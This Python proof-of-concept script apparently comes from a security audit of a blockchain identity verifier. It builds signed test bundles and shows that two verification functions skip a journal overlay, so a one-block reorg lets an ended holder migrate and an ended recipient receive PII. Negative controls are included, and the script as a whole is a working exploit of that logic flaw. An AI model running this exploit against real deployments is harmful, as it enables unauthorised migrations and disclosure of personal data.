#!/usr/bin/env python3
"""
PoC for XM-NEW2 (Class I — Confirmed White-Box Cross-Module Impl Exploit on bff37882, HIGH):
`verify_migration(mode="activate")` and `verify_federation_disclosure(phase="pii_disclosure")`
bypass their own transactional `ReadOnlyJournalOverlay` by passing `journal=None` to origin
status verification for `holder` (`L23524`), `dest_executor` (`L23349`), and Phase-2 `recipient`
(`L24239`) — enabling 1-block reorg resurrection of `SUBJECT_ENDED` entities even when ALL
caller signatures (`dest_accept_stmt` / L2 `approve-pii-disclosure`) are authentic!

Demonstrates on unmodified commit bff37882 (strict Draft 2020-12 jsonschema enabled):
  1. Vector A (`verify_migration` holder `SUBJECT_ENDED` at `seallink_verifier.py:23524`):
     - Holder, source executor, and destination executor build a 100% authentic exclusive migration
       activation bundle (`seallink-migration/1`, `migration-fence`, `holder_assent`, `migration-accept`).
     - Holder's bound origin is ended via confirmed `0x09(seallink-end/1)` at tip_height (`ch_mig_hend`).
     - `verify_migration(..., mode="activate", journal=j)` refuses `SUBJECT_ENDED` with ZERO
       closures persisted (`j.closures == {}`, `j.pos == 0`).
     - After a 1-block reorg drops `0x09(end)`, `verify_migration` **ADMITS** and commits `migration-applied`!
  2. Vector B (`verify_federation_disclosure(phase="pii_disclosure")` recipient `SUBJECT_ENDED` at `L24239`):
     - Holder, vault, and named recipient build a 100% authentic Phase-2 PII disclosure request
       with valid L2 `approve-pii-disclosure` owner command.
     - Recipient's bound origin is ended via confirmed `0x09(seallink-end/1)` at tip_height (`ch_fed_rend`).
     - `verify_federation_disclosure(phase="pii_disclosure", journal=j)` refuses `SUBJECT_ENDED`
       with ZERO closures persisted (`j.closures == {}`, `j.pos == 0`).
     - After a 1-block reorg drops `0x09(end)`, `verify_federation_disclosure` **ADMITS** PII disclosure
       to the ended recipient!
  3. Negative controls:
     - In `verify_migration`, when `source_executor`'s bound origin is ended (which DOES pass `eff_journal`
       and returns `_mig_refuse` at L23291–23302), `SUBJECT_ENDED` IS durably persisted and STILL refused
       after the identical 1-block reorg!
     - In `verify_federation_disclosure(phase="screening")` (which DOES pass `journal=fed_overlay` at L24239),
       recipient `SUBJECT_ENDED` IS durably persisted and STILL refused after the identical 1-block reorg!
"""
from __future__ import annotations

import copy
import sys
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be available"

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-xm-new2:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-xm-new2:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS_MAIN,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int = 748000, upd_h: int = 749000) -> None:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _mint_origin(
    ch: dict[str, Any],
    tag: str,
    reg_role_pin: dict[str, Any],
    k_reg_c: dict[str, Any],
    subj_pin: dict[str, Any],
    k_subj_o: dict[str, Any],
) -> tuple[str, dict[str, Any], str, dict[str, Any], dict[str, Any]]:
    k_bs, k_ss = _kp(f"{tag}-bs"), _kp(f"{tag}-ss")
    bseal_tx, sseal_tx = _h32(f"{tag}-bseal"), _h32(f"{tag}-sseal")
    _add_tx(ch, bseal_tx, 747900, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch, sseal_tx, 747900, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": subj_pin["name"], "intended_owner_policy": k_subj_o["owner_pol"]},
        "genesis": GENESIS_MAIN,
        "issuer": reg_role_pin,
        "name_recovery": {"mode": "none"},
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32(f"{tag}-req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": k_subj_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [k_reg_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32(f"{tag}-orig-atx")
    _add_tx(ch, orig_atx, 748000, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())
    nb_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS_MAIN,
        "name": subj_pin["name"],
        "network": "main",
        "origin_id": oid,
        "owner_policy": k_subj_o["owner_pol"],
        "registration": subj_pin["registration"],
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    nb_atx = _h32(f"{tag}-nb-atx")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = nb_atx
    _add_tx(
        ch, nb_atx, 748100, {},
        inputs=[_w_input(ch, bseal_tx, 0, k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0C, sl.object_id(nb_obj), reg_txid_hex=subj_pin["registration"]["txid"], reg_vout=subj_pin["registration"]["vout"]).hex(),
    )
    end_env = sl.sign_envelope(
        {
            "basis_sha256": _h32(f"{tag}-end-basis"),
            "genesis": GENESIS_MAIN,
            "issued_at": ch["block_times"]["750000"],
            "issuer": reg_role_pin,
            "network": "main",
            "origin_id": oid,
            "reason": "dissolution",
            "status_prev_outpoint": {"txid": sseal_tx, "vout": 0},
            "type": "seallink-end/1",
        },
        [k_reg_c["sk"]],
    )
    ob = {"name_binding": nb_obj, "name_binding_txid": nb_atx, "origin": orig_env, "origin_anchor_txid": orig_atx}
    return oid, ob, sseal_tx, k_ss, end_env


def _apply_end(ch: dict[str, Any], sseal_tx: str, k_ss: dict[str, Any], end_env: dict[str, Any], tag: str) -> dict[str, Any]:
    ch2 = copy.deepcopy(ch)
    end_tx = _h32(f"{tag}-end-tx")
    ch2["txs"][sseal_tx]["outputs"]["0"]["spent_by_txid"] = end_tx
    _add_tx(ch2, end_tx, 750000, {}, inputs=[_w_input(ch2, sseal_tx, 0, k_ss)], opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex())
    return ch2


def main() -> int:
    k_reg_o, k_reg_c = _kp("reg-o"), _kp("reg-c")
    reg_reg = {"txid": _h32("reg-reg"), "vout": 0}
    reg_role_pin = {"name": "id/reg", "owner_policy": k_reg_o["owner_pol"], "registration": reg_reg, "role_policy": {"m": 1, "pks": [k_reg_c["xonly"]]}}
    trusted_pins = [{"name": "id/reg", "registration": reg_reg}]
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        require_jsonschema=True,
        trusted_origin_issuer_pins=trusted_pins,
        enabled_modules={"core", "service-migration", "federated-screening"},
    )

    # =========================================================================
    # VECTOR A: verify_migration(mode="activate") holder SUBJECT_ENDED reorg resurrection
    # =========================================================================
    ch_mig = _make_chain()
    now = ch_mig["now"]
    _add_name(ch_mig, "id/reg", reg_reg, k_reg_o["owner_pol"], {"link": {"cred": k_reg_c["xonly"]}}, first_h=747500, upd_h=747600)
    k_src_o, k_src_r = _kp("src-o"), _kp("src-r")
    k_dst_o, k_dst_r = _kp("dst-o"), _kp("dst-r")
    k_h_o, k_h_g = _kp("h-o"), _kp("h-g")
    s_reg, d_reg, h_reg = {"txid": _h32("s-reg"), "vout": 0}, {"txid": _h32("d-reg"), "vout": 0}, {"txid": _h32("h-reg"), "vout": 0}
    src_pin = {"name": "id/src", "owner_policy": k_src_o["owner_pol"], "registration": s_reg}
    dst_pin = {"name": "id/dst", "owner_policy": k_dst_o["owner_pol"], "registration": d_reg}
    h_pin = {"name": "id/holder", "owner_policy": k_h_o["owner_pol"], "registration": h_reg}

    h_oid, h_ob, h_stat_tx, h_kss, h_end_env = _mint_origin(ch_mig, "holder", reg_role_pin, k_reg_c, h_pin, k_h_o)
    s_oid, s_ob, s_stat_tx, s_kss, s_end_env = _mint_origin(ch_mig, "src", reg_role_pin, k_reg_c, src_pin, k_src_o)

    s_man = {"network": "main", "owner": "id/src", "seq": 1, "service": {"actions": ["mail/read"], "endpoint": "https://src.example.com/sl", "receipt_key": k_src_r["xonly"], "service_type": "mail", "tls_spki_sha256": _h32("stls")}, "type": "seallink-manifest/1"}
    d_man = {"network": "main", "owner": "id/dst", "seq": 1, "service": {"actions": ["mail/read"], "endpoint": "https://dst.example.com/sl", "receipt_key": k_dst_r["xonly"], "service_type": "mail", "tls_spki_sha256": _h32("dtls")}, "type": "seallink-manifest/1"}
    h_man = {"network": "main", "owner": "id/holder", "providers": [{"label": "inbox", "provider": dst_pin, "service_type": "mail"}], "seq": 1, "type": "seallink-manifest/1"}
    _add_name(ch_mig, "id/src", s_reg, k_src_o["owner_pol"], {"link": {"origin": s_oid}, "m": {"h": sl.content_addr(s_man), "s": 1}}, first_h=748050, upd_h=749000)
    _add_name(ch_mig, "id/dst", d_reg, k_dst_o["owner_pol"], {"m": {"h": sl.content_addr(d_man), "s": 1}}, first_h=748050, upd_h=749000)
    _add_name(ch_mig, "id/holder", h_reg, k_h_o["owner_pol"], {"link": {"grant": k_h_g["xonly"], "origin": h_oid}, "m": {"h": sl.content_addr(h_man), "s": 1}}, first_h=748050, upd_h=749000)

    mid = _h32("mig-1")
    inv_d = {"holder_name": "id/holder", "items": [], "label": "inbox", "migration_id": mid, "service_type": "mail"}
    inv_sha = sl.sha256(sl.jcs_encode(inv_d)).hex()
    mig_p = {
        "dest_executor": dst_pin, "genesis": GENESIS_MAIN, "holder": h_pin, "inventory_sha256": inv_sha,
        "issued_at": now - 60, "journal_commitment": _h32("jcom"), "journal_pos": 1,
        "label": "inbox", "migration_id": mid, "network": "main", "outstanding_exposure": [],
        "service_type": "mail", "source_executor": src_pin, "type": "seallink-migration/1",
    }
    mig_env = sl.sign_envelope(mig_p, [k_src_r["sk"]])
    f_stmt = sl.sign_envelope({
        "genesis": GENESIS_MAIN, "issuer": src_pin, "network": "main",
        "not_after": now + 3600, "not_before": now - 60, "seq": 1, "statement_kind": "migration-fence",
        "subject": {"dest_executor": dst_pin, "holder": h_pin, "inventory_sha256": inv_sha, "migration_id": mid, "predecessor_grant_seals": [], "source_journal_commitment": mig_p["journal_commitment"], "source_journal_pos": 1},
        "type": "seallink-statement/1",
    }, [k_src_r["sk"]])
    d_stmt = sl.sign_envelope({
        "genesis": GENESIS_MAIN, "issuer": dst_pin, "network": "main",
        "not_after": now + 3600, "not_before": now - 60, "seq": 1, "statement_kind": "migration-accept",
        "subject": {"fencing_statement_id": sl.object_id(f_stmt["payload"]), "holder": h_pin, "inventory_sha256": inv_sha, "migration_id": mid, "source_executor": src_pin},
        "type": "seallink-statement/1",
    }, [k_dst_r["sk"]])
    h_assent = sl.sign_envelope({
        "expires_at": now + 3600, "genesis": GENESIS_MAIN, "issued_at": now - 60,
        "network": "main", "nonce": _h32("h-assent-n"), "party_id": "holder", "party_name": "id/holder", "party_role": "holder",
        "target_id": sl.object_id(mig_p), "target_type": "seallink-migration/1", "type": "seallink-assent/1",
    }, [k_h_g["sk"]])
    eb_act = {"dest_accept_stmt": d_stmt, "fencing_statement": f_stmt, "holder_assent": h_assent, "inventory": inv_d, "source_journal_commitment": mig_p["journal_commitment"], "source_journal_pos": 1}
    mans = {"id/src": s_man, "id/dst": d_man, "id/holder": h_man}

    # End holder's origin at block 750000 -> verify_migration refuses SUBJECT_ENDED with 0 closures -> reorg ADMITS!
    ch_mig_hend = _apply_end(ch_mig, h_stat_tx, h_kss, h_end_env, "holder")
    obs_hend = {s_oid: s_ob, h_oid: {**h_ob, "end_record": h_end_env}}
    obs_clean = {s_oid: s_ob, h_oid: h_ob}
    j_mig_v = sv.FencedJournal(_h32("j-mig-vuln"), chain_scope=("main", GENESIS_MAIN), enabled_modules=v.enabled_modules)

    rm1 = v.verify_migration(mig_env, eb_act, j_mig_v, _clean_ch(ch_mig_hend), mans, origin_bundles_by_oid=obs_hend, mode="activate", local_executor_pin=dst_pin)
    assert rm1.verdict == "REFUSE" and rm1.refusal_code == "SUBJECT_ENDED", rm1
    assert len(j_mig_v.closures) == 0 and j_mig_v.pos == 0, f"Expected 0 closures on holder SUBJECT_ENDED, got {j_mig_v.closures}"
    rm2 = v.verify_migration(mig_env, eb_act, j_mig_v, _clean_ch(ch_mig), mans, origin_bundles_by_oid=obs_clean, mode="activate", local_executor_pin=dst_pin)
    assert rm2.verdict == "ADMIT", f"Expected holder SUBJECT_ENDED reorg resurrection ADMIT, got {rm2}"

    # NEGATIVE CONTROL A: When source_executor's origin ends, verify_migration DOES persist SUBJECT_ENDED and blocks reorg!
    ch_mig_send = _apply_end(ch_mig, s_stat_tx, s_kss, s_end_env, "src")
    obs_send = {s_oid: {**s_ob, "end_record": s_end_env}, h_oid: h_ob}
    j_mig_nc = sv.FencedJournal(_h32("j-mig-nc"), chain_scope=("main", GENESIS_MAIN), enabled_modules=v.enabled_modules)
    rm_nc1 = v.verify_migration(mig_env, eb_act, j_mig_nc, _clean_ch(ch_mig_send), mans, origin_bundles_by_oid=obs_send, mode="activate", local_executor_pin=dst_pin)
    assert rm_nc1.verdict == "REFUSE" and rm_nc1.refusal_code == "SUBJECT_ENDED" and len(j_mig_nc.closures) == 1, (rm_nc1, j_mig_nc.closures)
    rm_nc2 = v.verify_migration(mig_env, eb_act, j_mig_nc, _clean_ch(ch_mig), mans, origin_bundles_by_oid=obs_clean, mode="activate", local_executor_pin=dst_pin)
    assert rm_nc2.verdict == "REFUSE" and rm_nc2.refusal_code == "SUBJECT_ENDED", rm_nc2

    # =========================================================================
    # VECTOR B: verify_federation_disclosure(phase="pii_disclosure") recipient SUBJECT_ENDED reorg resurrection
    # =========================================================================
    ch_fed = _make_chain()
    _add_name(ch_fed, "id/reg", reg_reg, k_reg_o["owner_pol"], {"link": {"cred": k_reg_c["xonly"]}}, first_h=747500, upd_h=747600)
    k_fo, k_fg, k_fdev, k_fexec = _kp("fed-ho"), _kp("fed-hg"), _kp("fed-dev"), _kp("fed-exec")
    k_ro, k_rg = _kp("fed-ro"), _kp("fed-rg")
    fh_reg, fr_reg = {"txid": _h32("fh-reg"), "vout": 0}, {"txid": _h32("fr-reg"), "vout": 0}
    fh_pin = {"name": "id/fholder", "owner_policy": k_fo["owner_pol"], "registration": fh_reg}
    fr_pin_base = {"name": "id/fpeer", "owner_policy": k_ro["owner_pol"], "registration": fr_reg}
    fr_pin = {"mode": "name", **fr_pin_base}

    r_oid, r_ob, r_stat_tx, r_kss, r_end_env = _mint_origin(ch_fed, "fed-rcpt", reg_role_pin, k_reg_c, fr_pin_base, k_ro)

    dseal_tx = _h32("fed-dseal")
    _add_tx(ch_fed, dseal_tx, 749000, {"0": {"script_pubkey_hex": k_fo["p2wpkh_spk"], "value_sat": 546}})
    f_de = {"ceiling": 2, "key": k_fdev["xonly"], "label": "dev1", "network": "main", "owner": "id/fholder", "presence": "declared", "salt": _h32("f-dsalt"), "seal": {"script_policy": k_fo["owner_pol"], "txid": dseal_tx, "vout": 0}, "type": "seallink-device-entry/1"}
    fdr, fdp = sl.build_salted_set_merkle([f_de], depth=16, mask_seed=b"\x82" * 32)
    fdh = {"merkle_root": fdr, "network": "main", "owner": "id/fholder", "seq": 1, "set_kind": "devices", "type": "seallink-set-head/1"}
    f_dpf = {"entry": f_de, "head": fdh, "proof": fdp[sl.signing_digest(f_de).hex()]}
    f_man = {"network": "main", "owner": "id/fholder", "seq": 1, "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(fdh)}}, "type": "seallink-manifest/1"}
    _add_name(ch_fed, "id/fholder", fh_reg, k_fo["owner_pol"], {"link": {"grant": k_fg["xonly"]}, "m": {"h": sl.content_addr(f_man), "s": 1}}, first_h=748050, upd_h=749000)
    _add_name(ch_fed, "id/fpeer", fr_reg, k_ro["owner_pol"], {"link": {"grant": k_rg["xonly"], "origin": r_oid}}, first_h=748050, upd_h=749000)

    ff_tx, fs_tx, fi_tx = _h32("ff"), _h32("fs"), _h32("fi")
    _add_tx(ch_fed, ff_tx, 749980, {"0": {"script_pubkey_hex": k_fo["p2wpkh_spk"], "spent_by_txid": fs_tx, "value_sat": 2000}})
    _add_tx(ch_fed, fs_tx, 749991, {"0": {"script_pubkey_hex": k_rg["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": k_fo["p2wpkh_spk"], "spent_by_txid": fi_tx, "value_sat": 1000}}, inputs=[_w_input(ch_fed, ff_tx, 0, k_fo)])
    fgp = {
        "capabilities": [{"action": "mail/read", "quotas": [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/fholder:work", "unit": "calls", "window": "term"}], "target": "mailbox:id/fholder:work"}],
        "executor": {"key": k_fexec["xonly"], "name": "id/fvault"},
        "genesis": GENESIS_MAIN,
        "issuer": {**fh_pin, "role_policy": {"m": 1, "pks": [k_fg["xonly"]]}},
        "min_depth": 1,
        "network": "main",
        "not_after_height": 755000,
        "not_before_height": 749990,
        "recent_block": _bh(749990),
        "recipient": fr_pin,
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": k_rg["owner_pol"], "txid": fs_tx, "vout": 0}},
        "type": "seallink-grant/1",
    }
    f_grant = sl.sign_envelope(fgp, [k_fg["sk"]])
    fgid = sl.object_id(fgp)
    _add_tx(ch_fed, fi_tx, 749992, {}, inputs=[_w_input(ch_fed, fs_tx, 1, k_fo)], opreturn_hex=sl.encode_opreturn(0x01, sl.signing_digest({"genesis": GENESIS_MAIN, "grant_content_addr": sl.content_addr(f_grant), "grant_id": fgid, "type": "seallink-issuance/1"}).hex()).hex())

    df = {"email": _h32("e")}
    fsha = sl.pii_disclosure_digest("id/fholder", "id/fpeer", "id/fvault", df)
    cmd_p2 = sl.sign_envelope(
        {"arguments": {"fields_sha256": fsha, "grant_id": fgid, "recipient_name": "id/fpeer", "route_mode": "direct"}, "command": "approve-pii-disclosure", "exp": now + 300, "genesis": GENESIS_MAIN, "iat": now, "level": 2, "network": "main", "nonce": _h32("fed-p2-n"), "owner": "id/fholder", "target_executor": "id/fvault", "type": "seallink-owner-command/1"},
        [k_fdev["sk"]],
    )
    f_pol = {"disclosure_fields": df, "local_executor_key": k_fexec["xonly"], "local_executor_name": "id/fvault", "trust_root_pin": fh_pin, "trusted_peers": ["id/fpeer"]}
    ch_fed_rend = _apply_end(ch_fed, r_stat_tx, r_kss, r_end_env, "fed-rcpt")

    ctx_p2_end = {"approval_command": cmd_p2, "device_proof": f_dpf, "disclosure_fields": df, "fields_sha256": fsha, "issuance_txid": fi_tx, "manifests": {"id/fholder": f_man}, "origin_bundles_by_oid": {r_oid: {**r_ob, "end_record": r_end_env}}, "peer_id": "id/fpeer", "phase": "pii_disclosure", "route_hops": [{"actor": "id/fpeer", "role": "recipient"}]}
    ctx_p2_clean = {**ctx_p2_end, "origin_bundles_by_oid": {r_oid: r_ob}}
    j_fed_v = sv.FencedJournal(_h32("j-fed-vuln"), chain_scope=("main", GENESIS_MAIN), enabled_modules=v.enabled_modules)

    rf1 = v.verify_federation_disclosure(f_pol, ctx_p2_end, f_grant, _clean_ch(ch_fed_rend), journal=j_fed_v)
    assert rf1.verdict == "REFUSE" and rf1.refusal_code == "SUBJECT_ENDED", rf1
    assert len(j_fed_v.closures) == 0 and j_fed_v.pos == 0, f"Expected 0 closures on Phase-2 recipient SUBJECT_ENDED, got {j_fed_v.closures}"
    rf2 = v.verify_federation_disclosure(f_pol, ctx_p2_clean, f_grant, _clean_ch(ch_fed), journal=j_fed_v)
    assert rf2.verdict == "ADMIT", f"Expected Phase-2 recipient SUBJECT_ENDED reorg resurrection ADMIT, got {rf2}"

    # NEGATIVE CONTROL B: Phase 1 (screening) DOES pass fed_overlay -> persists SUBJECT_ENDED and blocks reorg!
    j_fed_nc = sv.FencedJournal(_h32("j-fed-nc"), chain_scope=("main", GENESIS_MAIN), enabled_modules=v.enabled_modules)
    ctx_p1_end = {"issuance_txid": fi_tx, "origin_bundles_by_oid": {r_oid: {**r_ob, "end_record": r_end_env}}, "peer_id": "id/fpeer", "phase": "screening"}
    ctx_p1_clean = {"issuance_txid": fi_tx, "origin_bundles_by_oid": {r_oid: r_ob}, "peer_id": "id/fpeer", "phase": "screening"}
    rf_nc1 = v.verify_federation_disclosure(f_pol, ctx_p1_end, f_grant, _clean_ch(ch_fed_rend), journal=j_fed_nc)
    assert rf_nc1.verdict == "REFUSE" and rf_nc1.refusal_code == "SUBJECT_ENDED" and len(j_fed_nc.closures) == 1, (rf_nc1, j_fed_nc.closures)
    rf_nc2 = v.verify_federation_disclosure(f_pol, ctx_p1_clean, f_grant, _clean_ch(ch_fed), journal=j_fed_nc)
    assert rf_nc2.verdict == "REFUSE" and rf_nc2.refusal_code == "SUBJECT_ENDED", rf_nc2

    print(
        "[PASS] POSITIVE EXPLOIT (XM-NEW2): Both verify_migration(holder SUBJECT_ENDED @ L23524) and "
        "verify_federation_disclosure(phase='pii_disclosure', recipient SUBJECT_ENDED @ L24239) bypassed "
        "their ReadOnlyJournalOverlay (0 closures written) and ADMITTED ended subjects after a 1-block reorg!"
    )
    print(
        "[PASS] NEGATIVE CONTROL (XM-NEW2): verify_migration(source_executor SUBJECT_ENDED @ L23291) and "
        "verify_federation_disclosure(phase='screening', recipient SUBJECT_ENDED @ L24239) both persisted "
        "durable SUBJECT_ENDED closures and blocked 1-block reorg resurrection."
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
